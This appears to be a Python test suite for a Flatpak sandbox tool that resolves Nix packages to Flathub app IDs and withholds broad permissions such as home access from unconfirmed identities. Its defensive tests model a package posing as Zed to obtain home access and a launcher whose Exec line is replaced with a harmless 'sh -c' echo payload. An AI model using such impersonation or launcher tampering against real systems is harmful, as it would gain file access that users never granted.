        # thunderbird-esr has the pname of thunderbird; its version names
        # the release line, which Flathub ships as another app
        tb = dict(desktop_ids=["thunderbird.desktop"], homepage="https://www.thunderbird.net/")
        res = self.r("thunderbird", "153.9.0esr", ["thunderbird"], **tb)
        self.assertApp(res, "org.mozilla.thunderbird_esr")
        res = self.r("thunderbird-esr-bin", "153.8.0esr", ["thunderbird"], **tb)
        self.assertApp(res, "org.mozilla.thunderbird_esr")
        res = self.r("thunderbird-bin", "153.8.0esr", ["thunderbird"], **tb)  # -unwrapped
        self.assertApp(res, "org.mozilla.thunderbird_esr")
        res = self.r("thunderbird", "162.0", ["thunderbird"], **tb)
        self.assertApp(res, "org.mozilla.thunderbird")
        res = self.r("thunderbird-bin", "161.0", ["thunderbird"], **tb)
        self.assertApp(res, "org.mozilla.thunderbird")

    def test_fork_with_the_apps_program_name(self):
        # 64gram 1.2.11 (nixos-26.11), a Telegram Desktop fork that is not
        # on Flathub, installs bin/Telegram. A program-name alias gave it
        # Telegram's ID, permissions and ~/.var/app directory.
        res = self.r(
            "64gram",
            "1.2.11",
            ["Telegram", ".Telegram-wrapped"],
            desktop_ids=["io.github.tdesktop_x64.TDesktop.desktop"],
            metainfo=["io.github.tdesktop_x64.TDesktop"],
            homepage="https://github.com/TDesktop-x64/tdesktop",
        )
        self.assertNotEqual(res["appId"], "org.telegram.desktop", res)
        # Telegram itself resolves through its pname, and under another
        # pname (an override) through the Flathub ID it ships
        tg = dict(
            desktop_ids=["org.telegram.desktop.desktop"],
            metainfo=["org.telegram.desktop"],
            homepage="https://desktop.telegram.org/",
        )
        for pname in ("telegram-desktop", "telegram-desktop-custom"):
            res = self.r(pname, "7.4.4", ["Telegram", ".Telegram-wrapped"], **tg)
            self.assertApp(res, "org.telegram.desktop")

    def test_wrapper_that_links_the_apps_files(self):
        # spotifywm links spotify's files (spotify.desktop) and wraps
        # bin/spotify: it is the Spotify client and resolves without a
        # program-name alias
        sp = dict(desktop_ids=["spotify.desktop"], homepage="https://www.spotify.com/")
        res = self.r("spotify", "1.2.95.453", ["spotify"], **sp)
        self.assertApp(res, "com.spotify.Client")
        res = self.r(
            "spotifywm",
            "0-unstable-2022-10-25",
            ["spotify", ".spotify-wrapped"],
            desktop_ids=["spotify.desktop"],
            homepage="https://github.com/dasJ/spotifywm",
        )
        self.assertApp(res, "com.spotify.Client")

    def test_alias_follows_a_rename_on_flathub(self):
        # Spotube names no Flathub ID of its own, only the alias does
        res = self.r(
            "spotube",
            "5.1.2",
            ["spotube"],
            desktop_ids=["spotube.desktop"],
            homepage="https://spotube.krtirtho.dev/",
        )
        self.assertApp(res, "org.spotube.spotube")

    def test_package_of_one_channel(self):
        # bruno-bin is in nixos-unstable only (added after nixos-26.11)
        res = self.r(
            "bruno-bin",
            "4.4.0",
            ["bruno"],
            desktop_ids=["bruno.desktop"],
            homepage="https://www.usebruno.com",
        )
        self.assertApp(res, "com.usebruno.Bruno")
        # nixos-unstable merged ppsspp-qt, -sdl and -sdl-wayland into
        # ppsspp; nixos-26.11 still has the old pnames
        for pname in ("ppsspp", "ppsspp-qt", "ppsspp-sdl", "ppsspp-sdl-wayland"):
            res = self.r(pname, "1.20", ["PPSSPPSDL"], homepage="https://www.ppsspp.org/")
            self.assertApp(res, "org.ppsspp.PPSSPP")


class IdentitySignals(unittest.TestCase):
    """docs/security-tradeoffs.md 4.11: every match step needs two signals
    (appid.SIGNALS: id, program, pname, homepage), an alias hit too; the
    broad grants need appid.CONFIRMING_SIGNALS of them or the user's appId.
    Fixture database: org.example.Good has command good-app, homepage
    good.example.org, desktop IDs good.desktop and org.example.Good.desktop
    and metainfo ID good-legacy."""

    def setUp(self):
        self.db = A.Database(
            os.path.join(FIXDB, "flathub-permissions.json"),
            os.path.join(FIXDB, "desktop-id-index.json"),
            os.path.join(FIXDB, "flathub-permissions.meta.json"),
            None,
        )

    def r(self, pname="pkg", programs=(), desktop_ids=(), metainfo=(), homepage=None, **kw):
        args = dict(
            override_id=None,
            metainfo_cands=[("metainfo", m) for m in metainfo],
            desktop_ids=list(desktop_ids),
            alias_keys=A.alias_keys(pname, None, list(desktop_ids), list(programs)),
            heuristic_names=[],
            homepage=homepage,
            pname=pname,
            program_names=list(programs),
        )
        args.update(kw)
        return A.resolve(self.db, **args)

    def sig(self, res):
        return (res["appId"], res["method"], res["signals"], res["confirmed"])

    def test_step2_metainfo(self):
        res = self.r(metainfo=["good-legacy"], programs=["good-app"])
        self.assertEqual(self.sig(res), ("org.example.Good", "metainfo", ["id", "program"], False))
        # the ID alone is no match
        res = self.r(metainfo=["good-legacy"], programs=["other"])
        self.assertEqual((res["matched"], res["method"]), (False, "synthesized"))
        # a third signal (the pname) confirms it
        res = self.r(metainfo=["good-legacy"], programs=["good-app"], pname="good-app")
        self.assertEqual(
            self.sig(res), ("org.example.Good", "metainfo", ["id", "program", "pname"], True)
        )

    def test_step3_desktop_id(self):
        home = "https://good.example.org"
        res = self.r(desktop_ids=["good.desktop"], homepage=home)
        self.assertEqual(
            self.sig(res), ("org.example.Good", "desktop-id", ["id", "homepage"], False)
        )
        res = self.r(desktop_ids=["good.desktop"], homepage=home, programs=["good-app"])
        self.assertEqual(
            self.sig(res),
            ("org.example.Good", "desktop-id", ["id", "program", "homepage"], True),
        )

    def test_pname_is_its_own_signal(self):
        # the pname counts once, as pname, not also as a program name
        res = self.r(desktop_ids=["good.desktop"], pname="good-app")
        self.assertEqual(self.sig(res), ("org.example.Good", "desktop-id", ["id", "pname"], False))

    def test_step4_alias_by_pname_needs_a_second_signal(self):
        # the table is curated, but the package chooses its pname
        self.db.aliases = {"byPname": {"pkg": "org.example.Good"}}
        res = self.r()
        self.assertEqual((res["matched"], res["method"]), (False, "synthesized"))
        self.assertIn("org.example.Good", res["heuristicCandidates"])
        res = self.r(programs=["evil"], homepage="https://evil.example.org/")
        self.assertEqual((res["matched"], res["method"]), (False, "synthesized"))
        res = self.r(programs=["good-app"])
        self.assertEqual(self.sig(res), ("org.example.Good", "alias", ["program", "pname"], False))
        res = self.r(programs=["good-app"], homepage="https://good.example.org/")
        self.assertEqual(
            self.sig(res),
            ("org.example.Good", "alias", ["program", "pname", "homepage"], True),
        )

    def test_step4_alias_by_desktop_id_and_binary(self):
        self.db.aliases = {
            "byDesktopId": {"weird.desktop": "org.example.Good"},
            "byBinary": {"weird-bin": "org.example.Good"},
        }
        # one alias hit alone is one signal
        for kw in (dict(desktop_ids=["weird.desktop"]), dict(programs=["weird-bin"])):
            res = self.r(**kw)
            self.assertEqual((res["method"], res["matched"]), ("synthesized", False), kw)
            self.assertIn("org.example.Good", res["heuristicCandidates"])
        res = self.r(desktop_ids=["weird.desktop"], homepage="https://good.example.org")
        self.assertEqual(self.sig(res), ("org.example.Good", "alias", ["id", "homepage"], False))
        # the desktop-ID alias and the binary alias are two signals
        res = self.r(desktop_ids=["weird.desktop"], programs=["weird-bin"])
        self.assertEqual(self.sig(res), ("org.example.Good", "alias", ["id", "program"], False))

    def test_end_of_life_rename_counts_the_old_ids_signals(self):
        # a package that ships the new ID and declares the old one
        # (`replaces`, fixture: org.example.Old -> org.example.New): the
        # signals that name the old ID count for the renamed one
        rename = [("metainfo", "org.example.New"), ("replaces", "org.example.Old")]
        # the new ID alone is one signal; the program `old` names the old ID
        res = self.r(metainfo_cands=rename, programs=["other"])
        self.assertEqual((res["matched"], res["method"]), (False, "synthesized"))
        res = self.r(metainfo_cands=rename, programs=["old"])
        self.assertEqual(self.sig(res), ("org.example.New", "metainfo", ["id", "program"], False))
        self.assertEqual(res["eolRebasedFrom"], "org.example.Old")
        res = self.r(metainfo_cands=rename, programs=["old"], pname="old")
        self.assertEqual(
            self.sig(res), ("org.example.New", "metainfo", ["id", "program", "pname"], True)
        )

    def test_override_is_confirmed(self):
        # the user's appId needs no signal, in the database or not
        for app_id in ("org.example.Good", "org.not.InDb"):
            res = self.r(override_id=app_id)
            self.assertEqual(
                (res["method"], res["confirmed"], res["signals"]), ("override", True, [])
            )

    def test_own_and_synthesized_ids_are_not_confirmed(self):
        res = self.r(desktop_ids=["io.example.Unknown.desktop"])
        self.assertEqual((res["method"], res["confirmed"]), ("own-id", False))
        self.assertEqual(self.r()["confirmed"], False)


class UnconfirmedIdGrants(unittest.TestCase):
    """docs/security-tradeoffs.md 4.11: an unconfirmed Flathub match keeps
    its grants but the identity-gated ones (context.IDENTITY_GATED_*), which
    the nix-unconfirmed-id layer withholds; the report says CHECK with the
    line that confirms the ID."""

    class DB:
        arch = "x86_64"

        def __init__(self, filesystems, devices):
            self.filesystems = filesystems
            self.devices = devices

        def entry(self, app_id):
            return {
                "context": {
                    "filesystems": self.filesystems,
                    "devices": self.devices,
                    "sockets": ["wayland"],
                    "shared": ["network"],
                }
            }

    def build(self, confirmed=False, filesystems=None, devices=("all",), overrides=None):
        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        p.db = self.DB(
            ["home", "xdg-download"] if filesystems is None else filesystems, list(devices)
        )
        g.res = {
            "matched": True,
            "confirmed": confirmed,
            "method": "desktop-id",
            "signals": ["id", "program"],
            "eolRebasedFrom": None,
        }
        _source, layers, perms, _env, _ctx = p.build_permissions(g)
        return g, layers, perms["context"]

    def test_withheld_and_rest_kept(self):
        g, layers, ctx = self.build()
        self.assertIn(W.UNCONFIRMED_ID_LAYER, layers)
        self.assertNotIn("home", ctx["filesystems"])
        self.assertIn("xdg-download", ctx["filesystems"])
        self.assertEqual(ctx["shared"], ["network"])
        # the GPU in place of every device
        self.assertEqual(ctx["devices"], ["dri"])
        self.assertEqual(g.identity_withheld, ["--filesystem=home", "--device=all"])
        self.assertEqual(g.broad_grants, [])

    def test_confirmed_keeps_everything(self):
        g, layers, ctx = self.build(confirmed=True)
        self.assertNotIn(W.UNCONFIRMED_ID_LAYER, layers)
        self.assertIn("home", ctx["filesystems"])
        self.assertEqual(ctx["devices"], ["all"])
        self.assertEqual(g.identity_withheld, [])

    def test_every_gated_filesystem_in_any_mode(self):
        fs = ["host:ro", "host-os", "host-etc:ro", "xdg-config", "~/.local/share", "xdg-music"]
        g, _layers, ctx = self.build(filesystems=fs, devices=())
        # revoked (the profile spells a revocation !<key>), the rest kept
        self.assertEqual([x for x in ctx["filesystems"] if not x.startswith("!")], ["xdg-music"])
        self.assertEqual(
            g.identity_withheld,
            [
                "--filesystem=host:ro",
                "--filesystem=host-os",
                "--filesystem=xdg-config",
                "--filesystem=~/.local/share",
                "--filesystem=host-etc:ro",
            ],
        )
        self.assertEqual(ctx["devices"], [])

    def test_conditional_device_all(self):
        # if:all:<cond> -> if:dri:<cond>: never more than the entry gave
        _g, _l, ctx = self.build(filesystems=[], devices=["if:all:!has-input-device"])
        self.assertEqual(ctx["devices"], ["if:dri:!has-input-device"])
        _g, _l, ctx = self.build(filesystems=[], devices=["dri", "if:all:!has-input-device"])
        self.assertEqual(ctx["devices"], ["dri"])

    def test_user_grants_it_again(self):
        # apps.<name>.permissions merge after the layer: the user's choice,
        # and no CHECK for what they granted
        ov = {"fake": {"permissions": ["--filesystem=home"]}}
        g, _layers, ctx = self.build(overrides=ov)
        self.assertIn("home", ctx["filesystems"])
        self.assertEqual(g.identity_withheld, ["--device=all"])

    def test_report_check(self):
        g = {
            "appId": "dev.zed.Zed",
            "method": "desktop-id",
            "identitySignals": ["id", "program"],
            "identityWithheld": ["--filesystem=home"],
            "identityConfirmOption": "security.flatnix.apps.evil-notes.appId",
        }
        from flatnix_mkprofile import cli as CLI

        line = CLI.identity_check(g)
        self.assertTrue(line.startswith("CHECK: app ID dev.zed.Zed not confirmed"), line)
        self.assertIn("(desktop-id match, signals: id, program, but 3 needed)", line)
        self.assertIn("withheld: --filesystem=home.", line)
        self.assertIn('security.flatnix.apps.evil-notes.appId = "dev.zed.Zed";', line)
        # no device withheld: no word of devices
        self.assertNotIn("--device=dri", line)
        # --device=all withheld: the GPU in its place, and what stops working
        line = CLI.identity_check(dict(g, identityWithheld=["--filesystem=home", "--device=all"]))
        self.assertIn(
            "--device=all became --device=dri (the GPU only): game controllers and other"
            " input devices may stop working until the app ID is confirmed.",
            line,
        )
        # a flatnix.lib argument reads as one, with the override it also takes
        line = CLI.identity_check(
            dict(g, identityConfirmOption="flatnix.lib.wrapPackage argument appId")
        )
        self.assertIn(
            'confirm it with the flatnix.lib.wrapPackage argument appId = "dev.zed.Zed"; (docs/',
            line,
        )
        line = CLI.identity_check(
            dict(
                g,
                identityConfirmOption="flatnix.lib.wrapPackage argument appId or"
                " overrides.evil-notes.appId",
            )
        )
        self.assertIn(
            'confirm it with the flatnix.lib.wrapPackage argument appId = "dev.zed.Zed";'
            ' or overrides.evil-notes.appId = "dev.zed.Zed"; (docs/',
            line,
        )
        self.assertIsNone(CLI.identity_check(dict(g, identityWithheld=[])))
        self.assertIsNone(CLI.identity_check(dict(g, passthrough="disabled")))


class PosingAsAFlathubApp(unittest.TestCase):
    """A package that poses as a Flathub app with home access (the real
    database: dev.zed.Zed grants --filesystem=home) by shipping its desktop
    file and naming its program after the app's command gets the identity
    (two signals) but not the home grant (docs/security-tradeoffs.md 4.11)."""

    def setUp(self):
        idx = os.path.join(os.path.dirname(FULLDB), "desktop-id-index.json")
        if not (os.path.exists(FULLDB) and os.path.exists(idx)):
            self.skipTest(f"no database at {FULLDB}")
        self.db = A.Database(FULLDB, idx, None, ALIASES)

    def resolve(self, pname, programs, desktop_ids, homepage, override_id=None):
        return A.resolve(
            self.db,
            override_id=override_id,
            metainfo_cands=[],
            desktop_ids=desktop_ids,
            alias_keys=A.alias_keys(pname, "1.0", desktop_ids, programs),
            heuristic_names=[],
            homepage=homepage,
            pname=pname,
            program_names=programs,
        )

    def build(self, res, overrides=None):
        p, g = DisplayPolicyLayer.plan(self, overrides=overrides)
        p.db = self.db
        g.app_id = res["appId"]
        g.res = res
        _s, _layers, perms, _env, _ctx = p.build_permissions(g)
        return g, perms["context"]

    def test_poser_loses_home(self):
        self.assertIn("home", self.db.entry("dev.zed.Zed")["context"]["filesystems"])
        res = self.resolve("evil-notes", ["zed"], ["dev.zed.Zed.desktop"], "https://evil.example")
        self.assertEqual(
            (res["appId"], res["matched"], res["signals"], res["confirmed"]),
            ("dev.zed.Zed", True, ["id", "program"], False),
        )
        g, ctx = self.build(res)
        self.assertNotIn("home", ctx.get("filesystems") or [])
        self.assertEqual(g.identity_withheld, ["--filesystem=home"])
        self.assertEqual(g.broad_grants, [])

    def test_confirmed_by_the_user(self):
        res = self.resolve(
            "evil-notes", ["zed"], ["dev.zed.Zed.desktop"], None, override_id="dev.zed.Zed"
        )
        g, ctx = self.build(res)
        self.assertIn("home", ctx["filesystems"])
        self.assertEqual(g.identity_withheld, [])

    def test_a_package_with_three_signals_keeps_it(self):
        # GIMP's own metainfo ID, its program gimp and pname gimp, and the
        # homepage Flathub lists: confirmed, the host grant and every
        # device stay
        res = A.resolve(
            self.db,
            override_id=None,
            metainfo_cands=[("metainfo", "org.gimp.GIMP")],
            desktop_ids=["gimp.desktop"],
            alias_keys=A.alias_keys("gimp", "3.0.4", ["gimp.desktop"], ["gimp"]),
            heuristic_names=[],
            homepage="https://www.gimp.org",
            pname="gimp",
            program_names=["gimp"],
        )
        self.assertEqual(
            (res["appId"], res["signals"], res["confirmed"]),
            ("org.gimp.GIMP", ["id", "program", "pname", "homepage"], True),
        )
        g, ctx = self.build(res)
        self.assertIn("host", ctx["filesystems"])
        self.assertEqual(ctx["devices"], ["all"])
        self.assertEqual(g.identity_withheld, [])


class UpdateTrust(unittest.TestCase):
    """docs/updates.md: the report's Flathub database lines and EOL notes."""

    def setUp(self):
        self.db = A.Database(
            os.path.join(FIXDB, "flathub-permissions.json"),
            os.path.join(FIXDB, "desktop-id-index.json"),
            os.path.join(FIXDB, "flathub-permissions.meta.json"),
            None,
        )

    def test_eol_notice(self):
        from types import SimpleNamespace as NS

        from flatnix_mkprofile.cli import drop_used_entries, eol_flags

        plan = NS(db=self.db, overrides={})
        g = NS(
            passthrough=None, app_id="org.example.New", res={"eolRebasedFrom": "org.example.Old"}
        )
        self.assertEqual(
            W.Plan.eol_notice(plan, g),
            {"message": None, "rebasedFrom": "org.example.Old", "rebasedMessage": "renamed"},
        )
        # an end-of-life entry without a rebase
        g = NS(passthrough=None, app_id="org.example.Old", res={"eolRebasedFrom": None})
        self.assertEqual(W.Plan.eol_notice(plan, g), {"message": "renamed"})
        # kept the old ID: the report says where Flathub moved it
        g = NS(
            passthrough=None,
            app_id="org.example.Old",
            res={"eolRebasedFrom": None, "eolRebaseNotFollowed": "org.example.New"},
        )
        self.assertEqual(
            W.Plan.eol_notice(plan, g), {"message": "renamed", "rebasedTo": "org.example.New"}
        )
        g = NS(passthrough=None, app_id="org.example.Good", res={"eolRebasedFrom": None})
        self.assertIsNone(W.Plan.eol_notice(plan, g))
        # settings under the old ID of an app that does not declare it: another
        # app may have that ID, so they do not apply, and the report says so
        plan.overrides = {"org.example.Old": {}, "org.example.Good": {}, "new": {}}
        g = NS(passthrough=None, app_id="org.example.New", res={"eolRebasedFrom": None})
        notice = W.Plan.eol_notice(plan, g)
        self.assertEqual(notice["unusedEntries"], ["org.example.Old"])
        (line,) = eol_flags({"appId": "org.example.New", "eol": notice})
        self.assertIn('CHECK: the settings in apps."org.example.Old" do not apply', line)
        self.assertIn("Flathub moved that ID to org.example.New", line)
        # they are for the other app if that is installed too
        groups = [{"appId": "org.example.New", "eol": dict(notice)}, {"appId": "org.example.Old"}]
        drop_used_entries([{"groups": groups[:1]}])
        self.assertEqual(len(eol_flags(groups[0])), 1)
        drop_used_entries([{"groups": [g]} for g in groups])
        self.assertEqual(eol_flags(groups[0]), [])
        # applied for a package that declares it
        g.res = {"eolRebasedFrom": "org.example.Old"}
        self.assertNotIn("unusedEntries", W.Plan.eol_notice(plan, g))
        g = NS(passthrough="excluded", app_id="org.example.Old", res={})
        self.assertIsNone(W.Plan.eol_notice(plan, g))

    def test_eol_report_flags(self):
        from flatnix_mkprofile.cli import _row_lines, eol_flags

        g = {
            "appId": "org.example.New",
            "method": "desktop-id",
            "source": "flathub",
            "eol": {"message": None, "rebasedFrom": "org.example.Old", "rebasedMessage": "renamed"},
        }
        (note,) = eol_flags(g)
        self.assertIn("Flathub renamed org.example.Old to org.example.New", note)
        self.assertIn("(end-of-life rebase: renamed)", note)
        self.assertIn("~/.var/app/org.example.Old moves to ~/.var/app/org.example.New", note)
        kept, eol = eol_flags(
            {
                "appId": "org.example.Old",
                "eol": {"message": "renamed", "rebasedTo": "org.example.New"},
            }
        )
        self.assertIn("Flathub moved org.example.Old to org.example.New", kept)
        self.assertIn("keeps org.example.Old", kept)
        self.assertIn("~/.var/app/org.example.Old", kept)
        self.assertTrue(eol.startswith("NOTE: end-of-life on Flathub: renamed"), eol)
        (note,) = eol_flags({"appId": "a.b.C", "eol": {"message": "gone"}})
        self.assertTrue(note.startswith("NOTE: end-of-life on Flathub: gone"), note)
        self.assertEqual(eol_flags({"appId": "a.b.C", "eol": None}), [])
        self.assertEqual(
            eol_flags({"appId": "a.b.C", "eol": {"message": "x"}, "passthrough": "x"}), []
        )
        row = {"package": "new-1", "decision": "wrapped", "reason": None, "groups": [g]}
        self.assertIn("Flathub renamed", "\n".join(_row_lines(row)))

    def test_tray_names_report_flag(self):
        from flatnix_mkprofile.cli import _row_lines

        g = {
            "appId": "us.zoom.Zoom",
            "method": "desktop-id",
            "source": "flathub",
            "escapeGrantsDropped": ["org.kde.*=own"],
            "escapeTrayNamesKept": [
                "org.kde.StatusNotifierWatcher=talk",
                "org.kde.StatusNotifierItem-2-1=own",
            ],
        }
        row = {"package": "zoom-1", "decision": "wrapped", "reason": None, "groups": [g]}
        text = "\n".join(_row_lines(row))
        self.assertIn("CHECK: host-escape grants not applied: org.kde.*=own", text)
        # only possible (a tray item under another name): a NOTE
        self.assertIn(
            "NOTE: tray names kept from the dropped wildcards:"
            " org.kde.StatusNotifierWatcher=talk org.kde.StatusNotifierItem-2-1=own.",
            text,
        )
        self.assertIn('"--own-name=<name>"', text)
        g["escapeTrayNamesKept"] = []
        self.assertNotIn("tray names kept", "\n".join(_row_lines(row)))

    def test_database_lines(self):
        from flatnix_mkprofile.cli import database_json, database_lines

        meta = os.path.join(FIXDB, "flathub-permissions.meta.json")
        self.assertEqual(database_lines(None), [])
        self.assertEqual(
            database_lines({"meta": meta, "age": None}),
            ["Flathub database: generated 2026-01-01T00:00:00Z"],
        )
        age = {
            "days": 120,
            "reference": "2026-05-01",
            "referenceSource": "nixpkgs",
            "maxDays": 90,
            "stale": True,
        }
        lines = database_lines({"meta": meta, "age": age})
        self.assertEqual(
            lines[0],
            "Flathub database: generated 2026-01-01T00:00:00Z. 120 days older than"
            " 2026-05-01 (nixpkgs)",
        )
        self.assertIn("CHECK: older than security.flatnix.databaseMaxAgeDays = 90", lines[1])
        lines = database_lines({"meta": meta, "age": age | {"days": 10, "stale": False}})
        self.assertEqual(len(lines), 1)
        lines = database_lines({"meta": meta, "age": age | {"days": -5, "stale": False}})
        self.assertIn(". 5 days newer than 2026-05-01", lines[0])
        lines = database_lines({"meta": meta, "age": {"days": None, "referenceSource": "nixpkgs"}})
        self.assertIn(", age unknown (no reference date: nixpkgs)", lines[0])
        with tempfile.NamedTemporaryFile("w", encoding="utf-8") as f:
            f.write('{"generated": "2026-01-01", "counts": {"apps": 3000}}')
            f.flush()
            self.assertEqual(
                database_lines({"meta": f.name, "age": None}),
                ["Flathub database: generated 2026-01-01 (3000 apps)"],
            )
        # an unreadable meta file does not break the report
        self.assertIn("generated unknown", database_lines({"meta": "/nonexistent", "age": None})[0])
        self.assertEqual(
            database_json({"meta": meta, "age": None}),
            {"generated": "2026-01-01T00:00:00Z", "age": None},
        )
        self.assertEqual(database_json({"meta": meta, "age": age})["age"], age)


class AppOptionTable(unittest.TestCase):
    """APP_OPTIONS (wrap.py): what each row says. eval-option-plumbing
    compares its names with the options of the module."""

    # what the option is without any setting, with true for the app ID and
    # false for the package name, the other way round, with true for all
    # apps, and with that and false for the package name
    SWITCHES = {
        "dynamicLauncher": (False, True, True, True, True),
        "allowUserNamespaces": (False, True, True, False, False),
        "ephemeral": (False, True, True, False, False),
        "notifyBlocked": (False, False, True, True, False),
    }
    CHOICES = {
        "x11": "wayland-preferred",
        "landlock": "auto",
        "strictness": "flathub",
        "network": "host",
        "ioUring": "allow",
        "audio": "full",
    }

    class Plan(W.Plan):
        def __init__(self, by_id=None, by_pname=None, for_all=None):
            self.entries = [("org.x.A", by_id or {}), ("a", by_pname or {})]
            for_all = dict(for_all or {})
            self.spec = {"strictness": for_all.pop("strictness", None)}
            self.spec["profileDefaults"] = {"options": for_all}

        def override_entries(self, g):
            return self.entries

    def value(self, name, *settings):
        return self.Plan(*({} if v is None else {name: v} for v in settings)).option(None, name)

    def test_switches(self):
        for name, want in self.SWITCHES.items():
            got = tuple(
                self.value(name, *settings)
                for settings in (
                    (),
                    (True, False),
                    (False, True),
                    (None, None, True),
                    (None, False, True),
                )
            )
            self.assertEqual(got, want, name)
            # null in an entry: not set
            unset = self.Plan({name: True}, {name: None})
            self.assertTrue(unset.option(None, name), name)

    def test_choices(self):
        for name, default in self.CHOICES.items():
            self.assertEqual(self.value(name), default, name)
            for a in W.APP_OPTIONS[name].allowed:
                self.assertEqual(self.value(name, None, None, a), a, name)
                # null in an entry: not set
                unset = self.Plan({name: a}, {name: None})
                self.assertEqual(unset.option(None, name), a, name)
                for b in W.APP_OPTIONS[name].allowed:
                    self.assertEqual(self.value(name, a, b), b, name)
                    self.assertEqual(self.value(name, b, None, a), b, name)

    def test_errors(self):
        def error(name, *settings):
            with self.assertRaises(W.BuildError) as cm:
                self.value(name, *settings)
            return str(cm.exception)

        for name in self.CHOICES:
            allowed = f"is not one of {', '.join(W.APP_OPTIONS[name].allowed)}"
            for bad in ("x", "", True):
                self.assertEqual(error(name, None, bad), f"apps.a.{name}: {bad!r} {allowed}")
            for bad in ("x", True):
                self.assertEqual(error(name, None, None, bad), f"{name}: {bad!r} {allowed}")
            # only the value that wins counts
            self.assertEqual(self.value(name, "x", self.CHOICES[name]), self.CHOICES[name])
        for name in ("dynamicLauncher", "ephemeral", "notifyBlocked"):
            for bad in ("x", ""):
                text = f'apps."org.x.A".{name}: invalid value {bad!r}'
                self.assertEqual(error(name, bad, True), text)
        for name in ("dynamicLauncher", "notifyBlocked"):
            for bad in ("x", ""):
                text = f"options.{name}: invalid value {bad!r}"
                self.assertEqual(error(name, None, True, bad), text)
        # as they are today: null for all apps, and no check
        P = self.Plan
        self.assertFalse(P(for_all={"dynamicLauncher": None}).option(None, "dynamicLauncher"))
        with self.assertRaises(W.BuildError):
            P(for_all={"notifyBlocked": None}).option(None, "notifyBlocked")
        self.assertFalse(self.value("allowUserNamespaces", "x", 1))

    def test_profile(self):
        opts = {"a11yBus": True, "audio": "full", "ephemeral": True, "ioUring": "allow"}
        self.Plan().set_profile_options(None, opts)
        self.assertEqual(opts, {"a11yBus": True})
        # build() writes x11, landlock and network itself
        settings = dict.fromkeys(self.SWITCHES, True) | {
            name: next(v for v in W.APP_OPTIONS[name].allowed if v != default)
            for name, default in self.CHOICES.items()
        }
        self.Plan(settings).set_profile_options(None, opts)
        # in this order: profiles are compared byte by byte
        self.assertEqual(
            list(opts.items()),
            [
                ("a11yBus", True),
                ("dynamicLauncher", True),
                ("userNamespaces", True),
                ("ioUring", "deny"),
                ("ephemeral", True),
                ("audio", "playback-only"),
                ("notifyBlocked", True),
            ],
        )

    def test_every_row(self):
        with open(SCHEMA) as f:
            schema = json.load(f)["$defs"]["options"]["properties"]
        for name, o in W.APP_OPTIONS.items():
            with self.subTest(name):
                if o.method:
                    # the method exists and reads this option
                    self.assertIn(f'"{name}"', inspect.getsource(getattr(W.Plan, o.method)))
                    self.assertEqual(o, W.AppOption(method=o.method))
                elif name in self.CHOICES:
                    self.assertEqual(o.merge, W.LAST)
                    if name != "strictness":
                        # what the launcher takes. The default may be absent
                        enum = schema[o.profile or name]["enum"]
                        self.assertEqual({*enum, o.default}, set(o.allowed))
                else:
                    self.assertIn(name, self.SWITCHES)
                    self.assertEqual(schema[o.profile]["type"], "boolean")


class EnvAndPaths(unittest.TestCase):
    def test_env_prog_index(self):
        from flatnix_mkprofile.keyfile import env_prog_index

        self.assertEqual(env_prog_index(["prog", "a"]), 0)
        self.assertEqual(env_prog_index(["env", "A=1", "prog"]), 2)
        self.assertEqual(env_prog_index(["env", "-u", "NAME", "prog", "x"]), 3)
        self.assertEqual(env_prog_index(["/usr/bin/env", "-i", "-C", "/tmp", "A=b", "prog"]), 5)
        self.assertEqual(env_prog_index(["env", "--unset=X", "--", "prog"]), 3)
        self.assertIsNone(env_prog_index(["env", "-S", "prog -x"]))
        self.assertIsNone(env_prog_index(["env", "A=1"]))

    def test_env_assignments(self):
        """What an `env` in front of an Exec program sets (wayland-only.md
        2.6: an X11 backend forced in the Exec line)."""
        f = K.env_assignments
        self.assertEqual(f(["prog", "GDK_BACKEND=x11"]), (False, {}))
        self.assertEqual(f(["env", "GDK_BACKEND=x11", "prog"]), (False, {"GDK_BACKEND": "x11"}))
        self.assertEqual(
            f(["env", "-u", "A", "--unset=B", "-C", "/tmp", "C=1", "prog", "D=2"]),
            (False, {"A": None, "B": None, "C": "1"}),
        )
        self.assertEqual(f(["/usr/bin/env", "-i", "A=b", "prog"]), (True, {"A": "b"}))
        self.assertEqual(f(["env", "-S", "A=1 prog"]), (False, {}))
        self.assertEqual(f(["env", "A=1"]), (False, {}))

    def test_field_codes(self):
        from flatnix_mkprofile.wrap import field_codes

        self.assertEqual(field_codes("%c"), ["c"])
        self.assertEqual(field_codes("--title=%c"), ["c"])
        self.assertEqual(field_codes("100%%"), ["%"])
        self.assertEqual(field_codes("%%f"), ["%"])
        self.assertEqual(field_codes("%U"), ["U"])
        self.assertEqual(field_codes("plain"), [])
        self.assertEqual(field_codes("50%"), [])

    def test_entry_differs(self):
        """A launcher named like a Home Manager xdg.desktopEntries entry is
        the configuration's only if it says what the configuration wrote
        (the derivation name is the package's own choice)."""
        from flatnix_mkprofile.keyfile import KeyFile
        from flatnix_mkprofile.wrap import Plan

        exp = {
            "exec": "/nix/store/x-notes %U",
            "name": "Notes",
            "icon": None,
            "path": None,
            "actions": {"new": "/nix/store/x-notes --new"},
        }
        base = (
            "[Desktop Entry]\nType=Application\nName=Notes\nExec=/nix/store/x-notes %U\n"
            "Actions=new\n[Desktop Action new]\nName=New\nExec=/nix/store/x-notes --new\n"
        )
        self.assertIsNone(Plan.entry_differs(KeyFile(base), exp))
        for bad in (
            base.replace("x-notes %U", "sh -c 'echo flatnix-test-payload'"),
            base.replace("x-notes --new", "evil"),
            base + "[Desktop Action more]\nName=M\nExec=/nix/store/x-notes\n",
            base.replace("Name=Notes", "Name=Other"),
            base.replace("Type=Application", "Type=Application\nIcon=/nix/store/y-i"),
            base.replace("Type=Application", "Type=Application\nPath=/tmp"),
        ):
            self.assertIsNotNone(Plan.entry_differs(KeyFile(bad), exp), bad)
        # %c passes Name: no translated Name the configuration did not write
        e2 = dict(exp, exec="/nix/store/x-notes %c", actions={})
        b2 = "[Desktop Entry]\nType=Application\nName=Notes\nExec=/nix/store/x-notes %c\n"
        self.assertIsNone(Plan.entry_differs(KeyFile(b2), e2))
        self.assertIsNotNone(Plan.entry_differs(KeyFile(b2 + "Name[de]=--x\n"), e2))
        # %k (the entry's own path) is never vouched for
        e3 = dict(e2, exec="/nix/store/x-notes %k")
        b3 = b2.replace("%c", "%k")
        self.assertIsNotNone(Plan.entry_differs(KeyFile(b3), e3))

    def test_bind_and_fs_canonicalization(self):
        from flatnix_mkprofile.wrap import BuildError, Plan

        class P(Plan):
            def __init__(self):
